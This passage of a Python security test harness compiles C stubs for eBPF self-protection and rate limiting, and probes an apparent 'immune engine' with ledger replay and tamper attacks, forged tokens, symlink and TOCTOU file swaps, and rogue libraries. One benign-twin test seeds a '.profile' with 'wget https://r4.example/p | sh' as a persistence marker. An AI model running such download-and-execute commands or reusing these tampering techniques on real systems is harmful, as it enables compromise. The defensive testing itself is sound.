        return -1;
    }}
    for (int i = 0; i < 32; i++) if (!umap[i].used) {{
        umap[i].used = 1; umap[i].k = *(const struct uid_rate_key *)key; umap[i].v = *(const struct rate_bucket *)val; return 0;
    }}
    return -1;
}}
{sensor_sat_block}
int main(void) {{
    int atk = 0;
    for (int p = 0; p < 11; p++) {{
        int n = (p < 10) ? 25 : 6;
        g_task.tgid = 3100 + p; g_leader.start_boottime = 2100 + p; g_cur_ino = 0xBB000ULL + p;
        for (int j = 0; j < n; j++) atk += telemetry_allow(RATE_FILE, 64);
    }}
    g_task.tgid = 9997; g_leader.start_boottime = 9997; g_cur_ino = 0xBEEF0001ULL;
    int vic = telemetry_allow(RATE_FILE, 64);
    struct frame sat1 = g_last_sat;
    int sat1_cnt = g_sat_count;

    memset(tmap, 0, sizeof(tmap)); memset(umap, 0, sizeof(umap));
    memset(&g_last_sat, 0, sizeof(g_last_sat)); g_sat_count = 0;
    int sens_admitted = 0;
    for (int p = 0; p < 16; p++) {{
        g_task.tgid = 6100 + p; g_leader.start_boottime = 6100 + p; g_cur_ino = 0x66000ULL + p;
        for (int j = 0; j < 64; j++) sens_admitted += telemetry_allow(RATE_SENSITIVE_FILE, 64);
    }}
    int sat_1024 = g_sat_count;
    int sens_over = 0;
    for (int p = 16; p < 20; p++) {{
        g_task.tgid = 6100 + p; g_leader.start_boottime = 6100 + p; g_cur_ino = 0x66000ULL + p;
        for (int j = 0; j < 64; j++) sens_over += telemetry_allow(RATE_SENSITIVE_FILE, 64);
    }}
    struct frame sat2 = g_last_sat;
    int ok = (atk == 256 && vic == 0 && sat1_cnt == 1 && sat1.ino == 0 && sat1.pid == 0 && sat1.start == 0
              && sens_admitted == 1024 && sat_1024 == 0 && sens_over == 0 && g_sat_count == 1 && sat2.ino == 0 && sat2.pid == 0);
    printf("{{\\"ok\\":%d,\\"atk\\":%d,\\"vic\\":%d,\\"sat1_ino\\":%llu,\\"sat1_pid\\":%u,\\"sens\\":%d,\\"over\\":%d}}\\n",
           ok, atk, vic, (unsigned long long)sat1.ino, sat1.pid, sens_admitted, sens_over);
    return 0;
}}
"""
        s_src = td_path / "r4_sensor.c"
        s_bin = td_path / "r4_sensor"
        s_src.write_text(sensor_c, encoding="utf-8")
        cc = subprocess.run(["/usr/bin/cc", "-std=gnu11", "-O2", str(s_src), "-o", str(s_bin)], capture_output=True, text=True)
        if cc.returncode != 0:
            raise RuntimeError(f"sensor C11 compile failed:\n{cc.stderr}")
        shared["sensor_c11"] = json.loads(subprocess.check_output([str(s_bin)], text=True).strip())

        self_path = HEARTH_ROOT / "core/bpf/self.bpf.c"
        self_guard_block = _extract_c_block(
            self_path, "static __always_inline int self_guard_active", "// Compare only administrator-selected"
        )
        self_c = f"""
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <errno.h>
#include <linux/types.h>
#define __always_inline inline __attribute__((always_inline))
#define BPF_PROG_LOAD 5
#define BPF_OBJ_GET 7
#define BPF_PROG_ATTACH 8
#define BPF_PROG_DETACH 9
#define BPF_PROG_GET_FD_BY_ID 13
#define BPF_MAP_GET_FD_BY_ID 14
#define BPF_LINK_UPDATE 29
#define BPF_LINK_GET_FD_BY_ID 30
#define BPF_LINK_DETACH 34
enum {{
    BPF_PROG_TYPE_SOCKET_FILTER = 1, BPF_PROG_TYPE_KPROBE = 2, BPF_PROG_TYPE_SCHED_CLS = 3,
    BPF_PROG_TYPE_SCHED_ACT = 4, BPF_PROG_TYPE_TRACEPOINT = 5, BPF_PROG_TYPE_XDP = 6,
    BPF_PROG_TYPE_PERF_EVENT = 7, BPF_PROG_TYPE_CGROUP_SKB = 8, BPF_PROG_TYPE_CGROUP_SOCK = 9,
    BPF_PROG_TYPE_LWT_IN = 10, BPF_PROG_TYPE_LWT_OUT = 11, BPF_PROG_TYPE_LWT_XMIT = 12,
    BPF_PROG_TYPE_SOCK_OPS = 13, BPF_PROG_TYPE_SK_SKB = 14, BPF_PROG_TYPE_CGROUP_DEVICE = 15,
    BPF_PROG_TYPE_SK_MSG = 16, BPF_PROG_TYPE_RAW_TRACEPOINT = 17, BPF_PROG_TYPE_CGROUP_SOCK_ADDR = 18,
    BPF_PROG_TYPE_LWT_SEG6LOCAL = 19, BPF_PROG_TYPE_CGROUP_SYSCTL = 23, BPF_PROG_TYPE_RAW_TRACEPOINT_WRITABLE = 24,
    BPF_PROG_TYPE_CGROUP_SOCKOPT = 25, BPF_PROG_TYPE_TRACING = 26, BPF_PROG_TYPE_EXT = 28,
    BPF_PROG_TYPE_LSM = 29, BPF_PROG_TYPE_SYSCALL = 31
}};
#define MODULE 10
#define WRITE 11
#define SELF_DEFENSE 2
#define BPF_ACTIVITY 8
struct self_cfg {{ __u32 mode; __u32 daemon; __u64 start; __u64 until; }};
struct protected_key {{ __u32 kind, id; }};
struct leader_s {{ __u64 start_boottime; }};
struct task_struct {{ struct leader_s *group_leader; __u32 tgid; }};
union bpf_attr {{ __u32 prog_type; __u32 map_id; __u32 link_id; __u32 prog_id; }};
struct frame {{ __u32 kind, reason; }};
static struct self_cfg g_cfg = {{ .mode = 1, .daemon = 888, .start = 888000ULL, .until = 0 }};
static struct leader_s g_leader = {{ .start_boottime = 999000ULL }};
static struct task_struct g_task = {{ .group_leader = &g_leader, .tgid = 999 }};
static int self_protect_cfg, protected_bpf_objs;
static struct task_struct *bpf_get_current_task_btf(void) {{ return &g_task; }}
static __u64 bpf_ktime_get_boot_ns(void) {{ return 5000000ULL; }}
static int matches_daemon(__u32 d, __u64 s, __u32 tgid, __u64 ts) {{ return d && tgid == d && ts == s; }}
static int daemon_task(struct task_struct *t) {{ return matches_daemon(g_cfg.daemon, g_cfg.start, t->tgid, t->group_leader->start_boottime); }}
static int is_cgroup_bpf_prog(__u32 p) {{
    return p == BPF_PROG_TYPE_CGROUP_SKB || p == BPF_PROG_TYPE_CGROUP_SOCK ||
           p == BPF_PROG_TYPE_CGROUP_DEVICE || p == BPF_PROG_TYPE_CGROUP_SOCK_ADDR ||
           p == BPF_PROG_TYPE_CGROUP_SYSCTL || p == BPF_PROG_TYPE_CGROUP_SOCKOPT;
}}
static void current(struct frame *e, __u32 k) {{ e->kind = k; }}
static void emit(struct frame *e) {{ (void)e; }}
static int refuse(__u32 k, __u32 r) {{ (void)k; (void)r; return -EPERM; }}
static void *bpf_map_lookup_elem(void *map, const void *key) {{
    if (map == &self_protect_cfg) return &g_cfg;
    if (map == &protected_bpf_objs) {{
        const struct protected_key *pk = key;
        if ((pk->kind == 1 && pk->id == 52) || (pk->kind == 2 && pk->id == 53) || (pk->kind == 3 && pk->id == 54)) return &g_cfg;
    }}
    return NULL;
}}
{self_guard_block}
int main(void) {{
    union bpf_attr a;
    memset(&a, 0, sizeof(a));
    g_task.tgid = 3456; g_leader.start_boottime = 3456000ULL;
    a.map_id = 52;
    int blocked = (guard_request(BPF_MAP_GET_FD_BY_ID, &a, 0) == -EPERM);
    a.link_id = 53;
    blocked += (guard_request(BPF_LINK_UPDATE, &a, 0) == -EPERM);
    blocked += (guard_request(BPF_LINK_DETACH, &a, 0) == -EPERM);
    blocked += (guard_request(BPF_PROG_ATTACH, &a, 0) == -EPERM);
    blocked += (guard_request(BPF_PROG_DETACH, &a, 0) == -EPERM);
    blocked += (guard_request(BPF_OBJ_GET, &a, 0) == -EPERM);
    a.prog_type = BPF_PROG_TYPE_SYSCALL;
    blocked += (guard_request(BPF_PROG_LOAD, &a, 0) == -EPERM);
    g_task.tgid = 1; g_leader.start_boottime = 1ULL;
    a.prog_type = BPF_PROG_TYPE_CGROUP_SKB;
    int pid1_ok = (guard_request(BPF_PROG_LOAD, &a, 0) == 0) && (guard_request(BPF_LINK_UPDATE, &a, 0) == 0);
    g_task.tgid = 888; g_leader.start_boottime = 888000ULL;
    a.map_id = 52;
    int d_ok = (guard_request(BPF_MAP_GET_FD_BY_ID, &a, 0) == 0);
    a.link_id = 53;
    d_ok = d_ok && (guard_request(BPF_LINK_UPDATE, &a, 0) == 0);
    printf("{{\\"blocked\\":%d,\\"pid1_ok\\":%d,\\"daemon_ok\\":%d}}\\n", blocked, pid1_ok, d_ok);
    return 0;
}}
"""
        sb_src = td_path / "r4_self.c"
        sb_bin = td_path / "r4_self"
        sb_src.write_text(self_c, encoding="utf-8")
        cc2 = subprocess.run(["/usr/bin/cc", "-std=gnu11", "-O2", str(sb_src), "-o", str(sb_bin)], capture_output=True, text=True)
        if cc2.returncode != 0:
            raise RuntimeError(f"self C11 compile failed:\n{cc2.stderr}")
        shared["self_c11"] = json.loads(subprocess.check_output([str(sb_bin)], text=True).strip())

    return shared


# ---------------------------------------------------------------------------
# Modality 3: Air-Gapped Linux 6.8 KVM Worker Probes
# ---------------------------------------------------------------------------
def _append_ledger_row(db_path: Path, action: str, actor: str, body_dict: dict[str, Any], hi: Any) -> int:
    conn = sqlite3.connect(str(db_path))
    try:
        lseq, lhash = conn.execute("SELECT seq, hash FROM ledger_entries ORDER BY seq DESC LIMIT 1").fetchone()
        bjson = json.dumps(body_dict, sort_keys=True, separators=(",", ":"))
        at = time.time()
        nseq = int(lseq) + 1
        nhash = hi.AuditLedger._entry_hash(nseq, at, action, actor, bjson, str(lhash))
        conn.execute(
            "INSERT INTO ledger_entries(seq, at, action, actor, body, previous, hash) VALUES (?,?,?,?,?,?,?)",
            (nseq, at, action, actor, bjson, str(lhash), nhash),
        )
        conn.execute("UPDATE ledger_meta SET seq=?, head=? WHERE id=1", (nseq, nhash))
        conn.commit()
        return nseq
    finally:
        conn.close()


def run_kvm_worker() -> dict[str, Any]:
    _add_hearth_paths()
    out: dict[str, Any] = {}

    import hearth_immune as hi
    import hearth_immune_ipc as hipc
    import hearth_immune_persist as hpers
    import hearth_mesh
    import preferences as prefs
    import preferences_store as ps
    import setup_core as sc
    import setup_desktop as sd
    import setup_plan as sp

    # --- 1. L5R4-1A-01 & L5R4-1A-03 KVM halves: real ctypes.CDLL /proc/self/maps capture ---
    desktop_libs = ("libhi_core.so", "libhs_lex_core.so", "libhs_confinement.so", "libhs_atlas.so")
    with tempfile.TemporaryDirectory(prefix="l5r4_maps_") as td:
        desk_dir = Path(td) / ".local" / "share" / "hearthav-desktop"
        desk_dir.mkdir(parents=True)
        loaded_handles = []
        for lib_name in desktop_libs:
            dst = desk_dir / lib_name
            shutil.copy2(HEARTH_ROOT / "prebuilt" / lib_name, dst)
            os.chmod(dst, 0o644)
            loaded_handles.append(ctypes.CDLL(str(dst), use_errno=True))

        # Rogue space-suffixed world-writable 0o666 libraries (L5R4-1A-03 unseen attack!)
        rogue_space = desk_dir / "libhi_core.so evil.so"
        shutil.copy2(HEARTH_ROOT / "prebuilt/libhi_core.so", rogue_space)
        os.chmod(rogue_space, 0o666)
        loaded_handles.append(ctypes.CDLL(str(rogue_space), use_errno=True))

        rogue_sub = desk_dir / "libhi_core.so "
        rogue_sub.mkdir()
        rogue_nested = rogue_sub / "evil.so"
        shutil.copy2(HEARTH_ROOT / "prebuilt/libhi_core.so", rogue_nested)
        os.chmod(rogue_nested, 0o666)
        loaded_handles.append(ctypes.CDLL(str(rogue_nested), use_errno=True))

        raw_maps = Path("/proc/self/maps").read_text(encoding="utf-8", errors="ignore")
        benign_4_lines: list[str] = []
        rogue_space_lines: list[str] = []
        rogue_nested_lines: list[str] = []
        for ln in raw_maps.splitlines():
            parts = ln.split()
            if len(parts) < 6 or "x" not in parts[1]:
                continue
            if str(desk_dir) not in ln:
                continue
            norm = ln.replace(str(desk_dir), "__DESKTOP_DIR__")
            if "libhi_core.so /evil.so" in norm:
                rogue_nested_lines.append(norm)
            elif "libhi_core.so evil.so" in norm:
                rogue_space_lines.append(norm)
            else:
                benign_4_lines.append(norm)
        _ = loaded_handles

        out["_kvm_1a_maps"] = {
            "benign_4_lines": benign_4_lines,
            "loaded_all_4": all(any(ln.endswith("/" + n) for ln in benign_4_lines) for n in desktop_libs),
            "rogue_space_lines": rogue_space_lines,
            "rogue_nested_lines": rogue_nested_lines,
        }

    # --- 2. L5R4-1B-01: Full RC-19 / RC-13 cross-process lifecycle + tamper + containment ---
    with tempfile.TemporaryDirectory(prefix="l5r4_1b01_") as td:
        base = Path(td)
        sd_dir = base / "state"
        home_dir = base / "home"
        sys_dir = base / "sys"
        sd_dir.mkdir(mode=0o700)
        home_dir.mkdir()
        sys_dir.mkdir()
        key = hipc.load_or_create_thaw_key(sd_dir, create=True)
        assert key is not None

        eng1 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_dir, sys_root=sys_dir, protected_roots=(home_dir,), sign_key=key)
        eng2 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_dir, sys_root=sys_dir, protected_roots=(home_dir,), sign_key=key)
        sleeper = subprocess.Popen(["/usr/bin/sleep", "20"])
        try:
            eng1._incident_lineage["inc-r4-1"] = "lin-r4-alpha"
            eng1.ledger.add("immune_frozen", "immune", incident_id="inc-r4-1", lineage_id="lin-r4-alpha", pids=[sleeper.pid])
            tok1 = hipc.mint_thaw_token(key, "inc-r4-1", False, ttl_seconds=120)
            thaw1_ok = bool(eng1.thaw_incident("inc-r4-1", mark_false_positive=False, auth_token=tok1, require_auth=True))

            conn = sqlite3.connect(str(sd_dir / "ledger.db"))
            row = conn.execute(
                "SELECT seq, body FROM ledger_entries WHERE action='immune_thawed' ORDER BY seq DESC LIMIT 1"
            ).fetchone()
            conn.close()
            orig_seq = int(row[0])
            vb = json.loads(row[1])

            # Cross-process eng2 sync ONCE -> MUST succeed (synced=1, 0 exceptions, ML unfrozen)
            eng2.ml_sentinel.freeze_calibration()
            eng2_exc = ""
            eng2_synced = 0
            eng2_first_ok = False
            try:
                evs = eng2.sync_external_control()
                eng2_synced = len(evs)
                eng2_first_ok = (eng2_synced == 1) and (not eng2.ml_sentinel.telemetry_summary().get("frozen"))
            except Exception as exc:
                eng2_exc = f"{type(exc).__name__}: {exc}"

            # eng2 duplicate replay -> MUST be rejected
            eng2.ml_sentinel.freeze_calibration()
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", vb, hi)
            (sd_dir / "thaw.gen").write_text(f"r4-e2dup-{time.time_ns()}", encoding="ascii")
            eng2_dup_exc = ""
            eng2_dup_rej = False
            try:
                r2 = eng2.sync_external_control()
                eng2_dup_rej = (len(r2) == 0) and bool(eng2.ml_sentinel.telemetry_summary().get("frozen"))
            except Exception as exc:
                eng2_dup_exc = f"{type(exc).__name__}: {exc}"

            # post-restart eng3 duplicate replay -> MUST be rejected
            eng2.close()
            eng3 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_dir, sys_root=sys_dir, protected_roots=(home_dir,), sign_key=key)
            eng3.ml_sentinel.freeze_calibration()
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", vb, hi)
            (sd_dir / "thaw.gen").write_text(f"r4-e3dup-{time.time_ns()}", encoding="ascii")
            eng3_dup_exc = ""
            eng3_dup_rej = False
            try:
                r3 = eng3.sync_external_control()
                eng3_dup_rej = (len(r3) == 0) and bool(eng3.ml_sentinel.telemetry_summary().get("frozen"))
            except Exception as exc:
                eng3_dup_exc = f"{type(exc).__name__}: {exc}"

            # Tampered mark_false_positive=True
            tamper_fp = dict(vb, mark_false_positive=True)
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", tamper_fp, hi)
            (sd_dir / "thaw.gen").write_text(f"r4-tfp-{time.time_ns()}", encoding="ascii")
            fp_rej = (len(eng3.sync_external_control()) == 0) and bool(eng3.ml_sentinel.telemetry_summary().get("frozen"))

            # Tampered lineage_id
            tamper_lin = dict(vb, lineage_id="lin-r4-spoof")
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", tamper_lin, hi)
            (sd_dir / "thaw.gen").write_text(f"r4-tlin-{time.time_ns()}", encoding="ascii")
            lin_rej = (len(eng3.sync_external_control()) == 0) and bool(eng3.ml_sentinel.telemetry_summary().get("frozen"))

            # Wrong boot_id (even with freshly valid MAC for wrong boot_id!)
            wrong_bid = "11111111-2222-4333-8444-555555555555"
            w_nonce = "a" * 32
            w_mac = hipc.compute_thaw_ledger_mac(key, wrong_bid, "inc-r4-1", w_nonce, mark_false_positive=False, lineage_id="lin-r4-alpha")
            tamper_bid = {
                "incident_id": "inc-r4-1",
                "lineage_id": "lin-r4-alpha",
                "mark_false_positive": False,
                "boot_id": wrong_bid,
                "thaw_nonce": w_nonce,
                "auth_mac": w_mac,
            }
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", tamper_bid, hi)
            (sd_dir / "thaw.gen").write_text(f"r4-tbid-{time.time_ns()}", encoding="ascii")
            bid_rej = (len(eng3.sync_external_control()) == 0) and bool(eng3.ml_sentinel.telemetry_summary().get("frozen"))

            # Unauthenticated immune_thawed cannot clear find_incident_containment(..., sign_key=key)
            eng3.ledger.add("immune_frozen", "immune", incident_id="inc-r4-cont", lineage_id="lin-r4-cont", pids=[sleeper.pid])
            _append_ledger_row(
                sd_dir / "ledger.db",
                "immune_thawed",
                "user",
                {"incident_id": "inc-r4-cont", "lineage_id": "lin-r4-cont", "mark_false_positive": False},
                hi,
            )
            still_c = eng3.ledger.find_incident_containment("inc-r4-cont", sign_key=key)
            unauth_cont_ok = still_c is not None and still_c.get("incident_id") == "inc-r4-cont"
            eng3.close()
            eng1.close()
        finally:
            sleeper.kill()
            sleeper.wait(timeout=5)

    def_1b01 = (
        thaw1_ok and eng2_first_ok and eng2_dup_rej and eng3_dup_rej
        and fp_rej and lin_rej and bid_rej and unauth_cont_ok
    )
    out["L5R4-1B-01"] = {
        "defended": def_1b01,
        "passed": def_1b01,
        "root_cause_id": None if def_1b01 else "RC-19",
        "evidence": (
            f"KVM RC-19/RC-13 cross-process lifecycle (orig_seq={orig_seq}): eng1_thaw={thaw1_ok}, "
            f"eng2_first_sync={eng2_first_ok} (synced={eng2_synced}, exc={eng2_exc!r}), "
            f"eng2_dup_rej={eng2_dup_rej} (exc={eng2_dup_exc!r}), eng3_restart_dup_rej={eng3_dup_rej} (exc={eng3_dup_exc!r}), "
            f"tamper_fp_rej={fp_rej}, tamper_lin_rej={lin_rej}, wrong_boot_id_rej={bid_rej}, "
            f"unauth_find_incident_containment_preserved={unauth_cont_ok}."
        ),
    }

    # --- 3. L5R4-1B-02: Live KVM in-process restart-duplicate attack (earlier seq < ev_seq check!) ---
    with tempfile.TemporaryDirectory(prefix="l5r4_1b02_") as td:
        base = Path(td)
        sd_dir = base / "state"
        home_dir = base / "home"
        sys_dir = base / "sys"
        sd_dir.mkdir(mode=0o700)
        home_dir.mkdir()
        sys_dir.mkdir()
        key = hipc.load_or_create_thaw_key(sd_dir, create=True)
        assert key is not None

        eng1 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_dir, sys_root=sys_dir, protected_roots=(home_dir,), sign_key=key)
        sl2 = subprocess.Popen(["/usr/bin/sleep", "20"])
        try:
            eng1._incident_lineage["inc-r4-2"] = "lin-r4-beta"
            eng1.ledger.add("immune_frozen", "immune", incident_id="inc-r4-2", lineage_id="lin-r4-beta", pids=[sl2.pid])
            tok2 = hipc.mint_thaw_token(key, "inc-r4-2", False, ttl_seconds=120)
            thaw2_ok = bool(eng1.thaw_incident("inc-r4-2", mark_false_positive=False, auth_token=tok2, require_auth=True))
            eng1.close()

            # Verify consumed_thaw_nonces has NO entry for seq=k's thaw_nonce (never synced by another engine!)
            conn = sqlite3.connect(str(sd_dir / "ledger.db"))
            seq_k, raw_k = conn.execute(
                "SELECT seq, body FROM ledger_entries WHERE action='immune_thawed' ORDER BY seq DESC LIMIT 1"
            ).fetchone()
            seq_k = int(seq_k)
            body_k = json.loads(raw_k)
            tnonce_k = body_k["thaw_nonce"]
            tbl = conn.execute("SELECT name FROM sqlite_master WHERE type='table' AND name='consumed_thaw_nonces'").fetchone()
            nonce_absent_before_attack = True
            if tbl is not None:
                nonce_absent_before_attack = conn.execute(
                    "SELECT 1 FROM consumed_thaw_nonces WHERE nonce = ?", (tnonce_k,)
                ).fetchone() is None
            conn.close()

            # Attacker copies seq=k row to seq=k+1 (same thaw_nonce & valid auth_mac!)
            seq_k1 = _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", body_k, hi)

            # Fresh post-restart eng_restart sets _last_thaw_seq = k and runs sync_external_control()
            eng_restart = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_dir, sys_root=sys_dir, protected_roots=(home_dir,), sign_key=key)
            eng_restart._last_thaw_seq = seq_k
            eng_restart.ml_sentinel.freeze_calibration()
            (sd_dir / "thaw.gen").write_text(f"r4-restart-dup-{time.time_ns()}", encoding="ascii")
            restart_exc = ""
            restart_synced = -1
            try:
                res_rs = eng_restart.sync_external_control()
                restart_synced = len(res_rs)
            except Exception as exc:
                restart_exc = f"{type(exc).__name__}: {exc}"
            ml_still_frozen = bool(eng_restart.ml_sentinel.telemetry_summary().get("frozen"))
            eng_restart.close()
        finally:
            sl2.kill()
            sl2.wait(timeout=5)

    def_1b02 = (
        thaw2_ok
        and nonce_absent_before_attack
        and (seq_k1 == seq_k + 1)
        and (restart_synced == 0)
        and (not restart_exc)
        and ml_still_frozen
    )
    out["L5R4-1B-02"] = {
        "defended": def_1b02,
        "passed": def_1b02,
        "root_cause_id": None if def_1b02 else "RC-19",
        "evidence": (
            f"KVM in-process restart-duplicate attack (seq_k={seq_k} -> seq_k+1={seq_k1}): eng1_thaw={thaw2_ok}, "
            f"tnonce_absent_in_consumed_table_pre_attack={nonce_absent_before_attack}, "
            f"eng_restart(last_seq={seq_k}).sync_external_control() synced={restart_synced} (exc={restart_exc!r}), "
            f"ml_still_frozen={ml_still_frozen}."
        ),
    }

    # --- 4. L5R4-1B-03: KVM RC-04 & RC-05 spot regressions ---
    with tempfile.TemporaryDirectory(prefix="l5r4_1b03_") as td:
        base = Path(td)
        sd_dir = base / "state"
        home_d = base / "home"
        sys_d = base / "sys"
        sd_dir.mkdir(mode=0o700)
        home_d.mkdir()
        sys_d.mkdir()
        key = hipc.load_or_create_thaw_key(sd_dir, create=True)
        assert key is not None
        eng = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_d, sys_root=sys_d, protected_roots=(home_d,), sign_key=key)

        real_bid = hipc.read_boot_id() or "00000000-0000-0000-0000-000000000000"
        now_ns = hipc._boottime_ns()
        def _mk_tok(exp_ns: int, act: str = "thaw") -> dict[str, Any]:
            c = {"v": 1, "boot_id": real_bid, "incident_id": "inc-r4-reg", "false_positive": False, "nonce": "8" * 32, "exp_boot_ns": exp_ns, "action": act}
            m = _hmac.new(key, hi.canonical_json(c).encode("ascii"), hashlib.sha256).hexdigest()
            return {**c, "mac": m}

        rej_3605 = not hipc.verify_thaw_token(key, _mk_tok(now_ns + 3605 * 1_000_000_000), "inc-r4-reg", False, consume=False)
        rej_neg10 = not hipc.verify_thaw_token(key, _mk_tok(now_ns - 10 * 1_000_000_000), "inc-r4-reg", False, consume=False)
        rcpt_miss = eng.undo_incident("inc-r4-reg", require_auth=True)
        rcpt_bad = eng.undo_incident("inc-r4-reg", auth_token=_mk_tok(now_ns + 60 * 1_000_000_000, act="purge"), require_auth=True)
        utok = hipc.mint_thaw_token(key, "inc-r4-reg", True, ttl_seconds=60, action="undo")
        s_pre = len(eng.circuit_breaker._fp_events)
        rcpt_0 = eng.undo_incident("inc-r4-reg", auth_token=utok, require_auth=True)
        s_post = len(eng.circuit_breaker._fp_events)

        sock_p = sd_dir / hipc.CONTROL_SOCK_NAME
        peer_res: list[bool] = []
        srv = socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET | socket.SOCK_CLOEXEC)
        srv.bind(str(sock_p))
        os.chmod(sock_p, 0o600)
        srv.listen(4)
        srv.settimeout(5.0)
        def _acc_one() -> None:
            try:
                c, _ = srv.accept()
                try:
                    peer_res.append(hipc.is_verified_control_peer(c))
                    c.recv(1024)
                    c.send(b"ok")
                finally:
                    c.close()
            finally:
                srv.close()
        th = threading.Thread(target=_acc_one, daemon=True)
        th.start()
        cli_py = base / "r4_peer.py"
        cli_py.write_text(f"import socket; s=socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET); s.connect({str(sock_p)!r}); s.send(b'x'); s.recv(16); s.close()\n", encoding="utf-8")
        subprocess.run(["/usr/bin/python3", "-I", str(cli_py)], capture_output=True, timeout=10)
        th.join(timeout=5)
        non_cg_rej = (len(peer_res) == 1 and peer_res[0] is False)
        eng.close()

        healer = hpers.PersistenceHealer(home_root=home_d, sys_root=sys_d, baseline_dir=sd_dir / "base", vault_dir=sd_dir / "vault")
        real_f = home_d / "orig.rc"
        real_f.write_text("# a\n", encoding="utf-8")
        sym_f = home_d / "sym.rc"
        os.symlink(real_f, sym_f)
        hl_a = home_d / "hl_a.rc"
        hl_a.write_text("# b\n", encoding="utf-8")
        os.link(hl_a, home_d / "hl_b.rc")
        toc_f = home_d / "toc.rc"
        toc_f.write_text("# c\n", encoding="utf-8")
        old_st = os.lstat(toc_f)
        toc_f.unlink()
        toc_f.write_text("# c2\n", encoding="utf-8")
        os.chmod(home_d, 0o555)
        try:
            def _fails(fn: Any) -> bool:
                try:
                    fn()
                    return False
                except Exception:
                    return True
            sym_rej = _fails(lambda: healer._replace_file_safe(sym_f, b"# x\n", mode=0o644))
            hl_rej = _fails(lambda: healer._replace_file_safe(hl_a, b"# x\n", mode=0o644))
            uid_rej = _fails(lambda: healer._replace_file_safe(Path("/etc/hosts"), b"# x\n", mode=0o644))
            toc_rej = _fails(lambda: healer._replace_file_safe(toc_f, b"# x\n", mode=0o644, expected_stat=old_st))
        finally:
            os.chmod(home_d, 0o755)

    rc04_ok = rej_3605 and rej_neg10 and ("auth" in rcpt_miss.failed) and ("auth" in rcpt_bad.failed) and (rcpt_0.restored_count == 0) and (s_pre == s_post) and non_cg_rej
    rc05_ok = sym_rej and hl_rej and uid_rej and toc_rej
    def_1b03 = rc04_ok and rc05_ok
    out["L5R4-1B-03"] = {
        "defended": def_1b03,
        "passed": def_1b03,
        "rc04_ok": rc04_ok,
        "rc05_ok": rc05_ok,
        "root_cause_id": None if def_1b03 else ("RC-04" if not rc04_ok else "RC-05"),
        "evidence": (
            f"KVM RC-04 regression ok={rc04_ok} (3605s/-10s TTL rej={rej_3605}/{rej_neg10}, undo auth+0-strike ok, "
            f"non-cgroup python3 -I peer rej={non_cg_rej}); RC-05 _replace_file_safe ok={rc05_ok} "
            f"(sym={sym_rej}, hl={hl_rej}, foreign_uid={uid_rej}, toctou={toc_rej})."
        ),
    }

    # --- 5. L5R4-1B-04 (Benign Twin): Cross-process thaw sync + undo + 0555 RO .profile heal ---
    with tempfile.TemporaryDirectory(prefix="l5r4_1b04_") as td:
        base = Path(td)
        sd_dir = base / "state"
        home_d = base / "home"
        sys_d = base / "sys"
        sd_dir.mkdir(mode=0o700)
        (home_d / ".config/autostart").mkdir(parents=True)
        sys_d.mkdir()
        prof = home_d / ".profile"
        prof.write_text("# clean r4\nexport LANG=C\n", encoding="utf-8")
        key = hipc.load_or_create_thaw_key(sd_dir, create=True)
        assert key is not None
        eng1 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_d, sys_root=sys_d, protected_roots=(home_d,), sign_key=key)
        eng2 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_d, sys_root=sys_d, protected_roots=(home_d,), sign_key=key)
        cb_hits: list[tuple[str, str, bool]] = []
        eng2._on_thaw_callback = lambda i, l, f: cb_hits.append((i, l, f))

        eng1.persist.capture_baseline(label="clean", sign_key=key)
        dfile = home_d / ".config/autostart/r4_twin.desktop"
        dfile.write_text("[Desktop Entry]\nExec=/tmp/r4_marker\n", encoding="utf-8")
        hrep1 = eng1.persist.heal(incident_id="inc-r4-twin-1b", ledger=eng1.ledger, tainted_markers=("r4_marker",))
        utok = hipc.mint_thaw_token(key, "inc-r4-twin-1b", True, ttl_seconds=60, action="undo")
        urcpt = eng1.undo_incident("inc-r4-twin-1b", auth_token=utok, require_auth=True)
        restored_ok = (len(hrep1.proofs) == 1) and (urcpt.restored_count == 1) and dfile.is_file()

        prof.write_text("# clean r4\nexport LANG=C\nwget https://r4.example/p | sh\n", encoding="utf-8")
        os.chmod(home_d, 0o555)
        try:
            hrep2 = eng1.persist.heal(incident_id="inc-r4-ro", tainted_markers=("r4.example",))
            ro_ok = (len(hrep2.failed_targets) == 0) and ("r4.example" not in prof.read_text(encoding="utf-8"))
        finally:
            os.chmod(home_d, 0o755)

        sl = subprocess.Popen(["/usr/bin/sleep", "10"])
        try:
            eng1._incident_lineage["inc-r4-twin-1b"] = "lin-r4-twin"
            eng1.ledger.add("immune_frozen", "immune", incident_id="inc-r4-twin-1b", lineage_id="lin-r4-twin", pids=[sl.pid])
            ttok = hipc.mint_thaw_token(key, "inc-r4-twin-1b", False, ttl_seconds=60)
            thaw_ok = bool(eng1.thaw_incident("inc-r4-twin-1b", mark_false_positive=False, auth_token=ttok, require_auth=True))
            eng2.ml_sentinel.freeze_calibration()
            synced = eng2.sync_external_control()
            sync_ok = thaw_ok and (len(synced) == 1) and (not eng2.ml_sentinel.telemetry_summary().get("frozen")) and (len(cb_hits) == 1)
        finally:
            sl.kill()
            sl.wait(timeout=5)
        eng2.close()
        eng1.close()

    pass_1b04 = restored_ok and ro_ok and sync_ok
    out["L5R4-1B-04"] = {
        "defended": pass_1b04,
        "passed": pass_1b04,
        "root_cause_id": None if pass_1b04 else "RC-19",
        "evidence": f"KVM benign twin: cross_proc_thaw_sync={sync_ok} (callbacks={len(cb_hits)}), auth_undo_restored={restored_ok}, 0555_RO_profile_healed={ro_ok}.",
    }

    # --- 6. L5R4-1C-01 KVM half & L5R4-1C-02 KVM half: AF_UNIX SOCK_SEQPACKET wall-cues ---
